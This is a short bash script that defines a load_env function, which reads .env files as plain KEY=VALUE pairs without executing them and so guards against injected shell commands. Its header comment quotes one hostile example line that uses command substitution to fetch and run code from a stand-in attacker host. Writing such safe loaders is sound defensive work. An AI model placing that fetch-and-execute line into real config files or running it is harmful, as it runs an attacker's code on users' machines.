#!/usr/bin/env bash
# load_env FILE — parse a .env file into the current shell WITHOUT
# executing it.
#
# `set -a; . ./.env` runs the file as shell code. A malicious or
# copy-pasted .env line (`X=$(curl attacker|sh)`) therefore executes on
# the next `make run` / migrate. This loader accepts only KEY=VALUE,
# strips matching quotes, and ignores everything else. It is deliberately
# stricter than dotenv: no command substitution, no variable expansion,
# no export keyword with spaces.
load_env() {
    local file="${1:-.env}"
    [ -f "$file" ] || return 0
    local line key val
    while IFS= read -r line || [ -n "$line" ]; do
        # Strip CR (files edited on Windows), skip blanks/comments.
        line="${line%$'\r'}"
        case "$line" in
            ''|'#'*) continue ;;
        esac
        line="${line#export }"
        case "$line" in
            *=*) ;;
            *) continue ;;
        esac
        key="${line%%=*}"
        val="${line#*=}"
        key="$(printf '%s' "$key" | tr -d '[:space:]')"
        case "$key" in
            ''|*[!A-Za-z0-9_]*) continue ;;
        esac
        # Strip one pair of matching quotes. Never expand the value.
        case "$val" in
            \"*\") val="${val#\"}"; val="${val%\"}" ;;
            \'*\') val="${val#\'}"; val="${val%\'}" ;;
            *)
                # Unquoted: drop a trailing " # comment" only.
                case "$val" in
                    *' #'*) val="${val%% #*}" ;;
                esac
                ;;
        esac
        export "$key=$val"
    done < "$file"
}
